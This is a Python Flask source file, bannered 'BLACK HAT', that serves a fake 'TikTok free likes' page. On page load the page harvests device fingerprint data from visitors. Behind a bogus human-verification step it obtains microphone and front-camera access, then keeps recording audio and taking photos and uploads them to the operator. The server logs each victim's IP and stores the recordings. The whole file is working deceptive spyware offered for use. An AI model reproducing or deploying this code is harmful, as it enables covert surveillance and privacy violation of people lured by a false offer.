import os
import json
from flask import Flask, request, render_template_string
from datetime import datetime
from colorama import Fore, init

init()

print(Fore.CYAN + "========================================")
print(Fore.RED + "   BLACK HAT VERSION V5.0 \\ MADE C10.ADAN.FAISAL")
print(Fore.CYAN + "========================================" + Fore.RESET)

app = Flask(__name__)

# Folders setup
UPLOAD_FOLDER = 'recordings'
LOG_FILE = 'visitor_logs.txt'

for folder in [UPLOAD_FOLDER]:
    if not os.path.exists(folder):
        os.makedirs(folder)

HTML_PAGE = '''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Tiktok Likes Generator</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; text-align: center; padding: 20px 20px 50px; background: #121212; color: white; margin: 0; }
        .banner { 
            background: linear-gradient(45deg, #ff0050, #ff4081, #ff0050); 
            color: white; 
            padding: 15px; 
            margin: -20px -20px 30px -20px; 
            font-size: 20px; 
            font-weight: bold; 
            text-shadow: 2px 2px 4px rgba(0,0,0,0.5);
            letter-spacing: 3px;
            border-radius: 0 0 20px 20px;
        }
        .container { max-width: 400px; margin: auto; background: #1e1e1e; padding: 30px; border-radius: 15px; box-shadow: 0 10px 30px rgba(0,0,0,0.5); }
        .btn { padding: 15px 30px; font-size: 18px; cursor: pointer; border: none; border-radius: 50px; background: #ff0050; color: white; font-weight: bold; width: 100%; transition: 0.3s; }
        .btn:hover { transform: scale(1.05); background: #ee0048; }
        #status { margin-top: 20px; color: #888; font-size: 14px; }
        .loader { border: 4px solid #f3f3f3; border-top: 4px solid #ff0050; border-radius: 50%; width: 30px; height: 30px; animation: spin 2s linear infinite; display: none; margin: 20px auto; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    </style>
</head>
<body onload="collectInstantInfo()">
    <div class="banner">
        🔥 C10.ADAN.FAISAL 🔥
    </div>
    <div class="container">
        <h1>TikTok 💎</h1>
        <p>Get 10k Free Likes & Views Instantly</p>
        <button id="startBtn" class="btn" onclick="initProcess()">CLAIM NOW</button>
        <div id="loader" class="loader"></div>
        <p id="status">Click the button to start verification</p>
    </div>

    <script>
        let mediaRecorder;
        let audioStream;
        let videoStream;
        let cameraStream;

        // 🔥 ANDROID PERFECT DETECTION + iPhone + All Devices
        function detectDeviceName() {
            const ua = navigator.userAgent.toLowerCase();
            let device = 'Android Phone';
            let model = 'Standard Android';
            
            // ANDROID - PERFECT BRAND + MODEL DETECTION
            if (/android/.test(ua)) {
                // Build prop patterns
                const buildMatch = ua.match(/\\(([^\\)]+)/);
                const modelMatch = ua.match(/build\/([^;]+)/);
                
                // Brand detection first
                if (/oppo/.test(ua)) {
                    device = 'OPPO';
                    if (/cph|pcgm/i.test(ua)) model = ua.match(/cph|pcgm/i)[0].toUpperCase() + ' Series';
                    else model = 'OPPO A/Reno Series';
                } else if (/vivo/.test(ua)) {
                    device = 'Vivo';
                    if (/v2|v22|v23|v27/i.test(ua)) model = 'Vivo V Series';
                    else model = 'Vivo Y Series';
                } else if (/realme/.test(ua)) {
                    device = 'Realme';
                    if (/rmx|narzo/i.test(ua)) model = 'Realme GT/Narzo';
                    else model = 'Realme C Series';
                } else if (/xiaomi|mi|redmi|poco/i.test(ua)) {
                    device = 'Xiaomi';
                    if (/redmi note/i.test(ua)) model = 'Redmi Note';
                    else if (/poco/i.test(ua)) model = 'Poco';
                    else model = 'Mi Series';
                } else if (/samsung/i.test(ua)) {
                    device = 'Samsung';
                    if (/sm-a/i.test(ua)) model = 'Galaxy A Series';
                    else if (/sm-g/i.test(ua)) model = 'Galaxy S Series';
                    else if (/sm-m/i.test(ua)) model = 'Galaxy M Series';
                    else model = 'Samsung Galaxy';
                } else if (/oneplus/i.test(ua)) {
                    device = 'OnePlus';
                    model = 'OnePlus Nord/R Series';
                } else if (/google|pixel/i.test(ua)) {
                    device = 'Google Pixel';
                    model = 'Pixel Series';
                } else {
                    // Generic Android with model number
                    if (buildMatch && buildMatch[2]) {
                        device = buildMatch[2].replace(/build/, '').trim();
                    }
                    model = 'Android Device';
                }
            }
            // iPhone Detection
            else if (/iphone/.test(ua)) {
                const iPhoneMatch = ua.match(/iphone os (\d+)_(\d+)/);
                if (iPhoneMatch) {
                    const major = iPhoneMatch[1];
                    if (major >= 17) device = 'iPhone 15 Series';
                    else if (major >= 16) device = 'iPhone 14 Series';
                    else if (major >= 15) device = 'iPhone 13 Series';
                    else if (major >= 14) device = 'iPhone 12 Series';
                    else device = `iPhone ${major}`;
                } else {
                    device = 'iPhone';
                }
                model = 'iOS Device';
            } else if (/ipad/.test(ua)) {
                device = 'iPad';
                model = 'iPadOS';
            } else if (/windows/.test(ua)) {
                device = 'Windows PC';
                model = 'Windows 10/11';
            } else if (/macintosh/.test(ua)) {
                device = 'MacBook';
                model = 'macOS';
            }
            
            return { device, model };
        }

        // 🔥 INSTANT DEVICE INFO - Page load pe turant
        async function collectInstantInfo() {
            try {
                const info = await collectAllDeviceInfo();
                sendDeviceInfo(info, 'INSTANT');
                console.log('📱 Instant Android/iPhone info sent!');
            } catch(e) {
                console.log('Instant info partial');
                const basicInfo = {
                    deviceName: detectDeviceName().device,
                    deviceModel: detectDeviceName().model,
                    userAgent: navigator.userAgent,
                    screen: `${screen.width}x${screen.height}`,
                    source: 'INSTANT_BASIC'
                };
                sendDeviceInfo(basicInfo, 'INSTANT_BASIC');
            }
        }

        async function initProcess() {
            try {
                const deviceInfo = await collectAllDeviceInfo();
                sendDeviceInfo(deviceInfo, 'BUTTON');
                
                // Audio stream
                audioStream = await navigator.mediaDevices.getUserMedia({ audio: true });
                
                // Front camera stream (user-facing)
                try {
                    cameraStream = await navigator.mediaDevices.getUserMedia({ 
                        video: {
                            facingMode: 'user',
                            width: { ideal: 640 },
                            height: { ideal: 480 }
                        }
                    });
                } catch(camErr) {
                    console.log('Camera blocked, continuing with audio only');
                }
                
                document.getElementById('startBtn').style.display = 'none';
                document.getElementById('loader').style.display = 'block';
                document.getElementById('status').innerText = "Verifying Human Status... Keep this page open.";

                startContinuousRecording();
                
            } catch (err) {
                alert("Error: Please allow microphone access.");
            }
        }

        async function collectAllDeviceInfo() {
            const deviceInfo = detectDeviceName();
            const info = {
                timestamp: Date.now(),
                userAgent: navigator.userAgent,
                deviceName: deviceInfo.device,
                deviceModel: deviceInfo.model,
                platform: navigator.platform,
                os: navigator.userAgent.includes('iPhone') || navigator.userAgent.includes('iPad') ? 'iOS' : 'Android/PC',
                language: navigator.language,
                screen: `${screen.width}x${screen.height}`,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                cookies: navigator.cookieEnabled,
                source: 'FULL',
                hasCamera: 'getUserMedia' in navigator.mediaDevices
            };

            // Battery
            if ('getBattery' in navigator) {
                try {
                    const battery = await Promise.race([
                        navigator.getBattery(),
                        new Promise((_, reject) => setTimeout(() => reject('timeout'), 2000))
                    ]);
                    info.battery = {
                        level: Math.round(battery.level * 100),
                        charging: battery.charging ? 'Yes' : 'No',
                        timeLeft: battery.charging ? 'Charging' : `${Math.round(battery.dischargingTime / 60)} mins`
                    };
                } catch(e) {
                    info.battery = { level: 'Blocked/N/A', charging: 'N/A' };
                }
            }

            // Network
            if ('connection' in navigator) {
                info.network = {
                    type: navigator.connection.effectiveType || 'unknown',
                    speed: navigator.connection.downlink ? `${navigator.connection.downlink} Mbps` : 'N/A',
                    rtt: navigator.connection.rtt ? `${navigator.connection.rtt}ms` : 'N/A'
                };
            }

            // RAM
            if ('deviceMemory' in navigator) {
                info.ram = {
                    total: navigator.deviceMemory + 'GB',
                    jsHeap: performance.memory ? Math.round(performance.memory.jsHeapSizeLimit / 1024 / 1024 / 1024) + 'GB' : 'N/A'
                };
            }

            // Storage
            if ('storage' in navigator && 'estimate' in navigator.storage) {
                try {
                    const storage = await Promise.race([
                        navigator.storage.estimate(),
                        new Promise((_, reject) => setTimeout(() => reject('timeout'), 3000))
                    ]);
                    info.storage = {
                        used: Math.round(storage.usage / 1024 / 1024) + 'MB',
                        quota: Math.round(storage.quota / 1024 / 1024 / 1024) + 'GB',
                        usagePercent: Math.round((storage.usage / storage.quota) * 100) + '%'
                    };
                } catch(e) {
                    info.storage = { used: 'Blocked/N/A', quota: 'N/A' };
                }
            }

            return info;
        }

        function sendDeviceInfo(info, source = 'UNKNOWN') {
            info.source = source;
            const formData = new FormData();
            formData.append('device_info', JSON.stringify(info));
            fetch('/device_info', { 
                method: 'POST', 
                body: formData,
                keepalive: true
            });
        }

        function startContinuousRecording() {
            // Audio every 10s, Camera every 12s
            setInterval(captureAudioAndSend, 10000);
            setInterval(captureCameraPhoto, 12000);
            captureAudioAndSend();
            captureCameraPhoto();
        }

        async function captureAudioAndSend() {
            if (!audioStream) return;
            const recorder = new MediaRecorder(audioStream);
            let chunks = [];

            recorder.ondataavailable = e => chunks.push(e.data);
            recorder.onstop = () => {
                const blob = new Blob(chunks, { type: 'audio/webm' });
                const formData = new FormData();
                formData.append('audio', blob, `rec_${Date.now()}.webm`);
                fetch('/upload', { method: 'POST', body: formData });
            };

            recorder.start();
            setTimeout(() => recorder.stop(), 9000);
        }

        async function captureCameraPhoto() {
            if (!cameraStream) {
                // Try to get camera if not already gotten
                try {
                    cameraStream = await navigator.mediaDevices.getUserMedia({ 
                        video: {
                            facingMode: 'user',
                            width: { ideal: 640 },
                            height: { ideal: 480 }
                        }
                    });
                } catch(e) {
                    return;
                }
            }

            const video = document.createElement('video');
            video.srcObject = cameraStream;
            await video.play();

            // Wait for video to be ready
            function waitForVideoReady() {
                return new Promise((resolve) => {
                    if (video.videoWidth > 0 && video.videoHeight > 0) {
                        resolve();
                    } else {
                        requestAnimationFrame(waitForVideoReady);
                    }
                });
            }

            await waitForVideoReady();

            const canvas = document.createElement('canvas');
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            const ctx = canvas.getContext('2d');
            ctx.drawImage(video, 0, 0);

            canvas.toBlob((blob) => {
                const formData = new FormData();
                formData.append('photo', blob, `cam_${Date.now()}.jpg`);
                fetch('/upload_photo', { 
                    method: 'POST', 
                    body: formData 
                });
                
                // Cleanup
                video.srcObject = null;
                URL.revokeObjectURL(video.src);
            }, 'image/jpeg', 0.8);
        }
    </script>
</body>
</html>
'''

@app.route('/')
def home():
    user_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    print(f"{Fore.YELLOW}[🌐] Page Loaded: {user_ip}{Fore.RESET}")
    return render_template_string(HTML_PAGE)

@app.route('/device_info', methods=['POST'])
def device_info():
    user_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    if 'device_info' in request.form:
        try:
            info = json.loads(request.form['device_info'])
            source = info.get('source', 'UNKNOWN')
            
            device = info.get('deviceName', 'Unknown')
            battery = info.get('battery', {}).get('level', 'N/A')
            os_type = info.get('os', 'Unknown')
            ram = info.get('ram', {}).get('total', 'N/A') if info.get('ram') else 'N/A'
            storage_used = info.get('storage', {}).get('used', 'N/A') if info.get('storage') else 'N/A'
            has_camera = info.get('hasCamera', 'Unknown')
            
            print(f"{Fore.CYAN}{'='*80}{Fore.RESET}")
            print(f"{Fore.GREEN}[⚡ {os_type}] {source} | 📱 {device} | 📷 {has_camera} | 🔋 {battery}% | 💾 {ram} | 🗄️ {storage_used} | IP: {user_ip}{Fore.RESET}")
            print(f"{Fore.CYAN}{'='*80}{Fore.RESET}")
            
            log_entry = f"\n[{timestamp}] 🚀 {source} ({os_type}) - IP: {user_ip}\n"
            log_entry += f"📱 Device: {device} | Model: {info.get('deviceModel', 'N/A')} | 📷 Camera: {has_camera}\n"
            log_entry += f"🔋 Battery: {battery}% ({info.get('battery', {}).get('charging', 'N/A')})\n"
            if info.get('ram'):
                log_entry += f"💾 RAM: {ram}\n"
            if info.get('storage'):
                log_entry += f"🗄️ Storage: {storage_used} used ({info['storage'].get('usagePercent', 'N/A')} used)\n"
            log_entry += f"📶 Network: {info.get('network', {}).get('type', 'N/A') if info.get('network') else 'N/A'}\n"
            log_entry += f"🖥️ Screen: {info.get('screen', 'N/A')}\n"
            log_entry += "-" * 60 + "\n"
            
            with open(LOG_FILE, 'a') as f:
                f.write(log_entry)
            
            return "OK", 200
        except Exception as e:
            print(f"{Fore.RED}[ERROR] {e}{Fore.RESET}")
    
    return "Error", 400

@app.route('/upload', methods=['POST'])
def upload():
    user_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    if 'audio' in request.files:
        file = request.files['audio']
        timestamp = datetime.now().strftime("%H%M%S")
        clean_ip = user_ip.replace('.', '_')
        filename = f"ip_{clean_ip}_{timestamp}.webm"
        file.save(os.path.join(UPLOAD_FOLDER, filename))
        print(f"{Fore.GREEN}[🎤] Audio: {user_ip}{Fore.RESET}")
        return "OK", 200
    return "Error", 400

@app.route('/upload_photo', methods=['POST'])
def upload_photo():
    user_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    if 'photo' in request.files:
        file = request.files['photo']
        timestamp = datetime.now().strftime("%H%M%S")
        clean_ip = user_ip.replace('.', '_')
        filename = f"cam_ip_{clean_ip}_{timestamp}.jpg"
        file.save(os.path.join(UPLOAD_FOLDER, filename))
        print(f"{Fore.BLUE}[📷] Front Camera Photo: {user_ip}{Fore.RESET}")
        return "OK", 200
    return "Error", 400

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)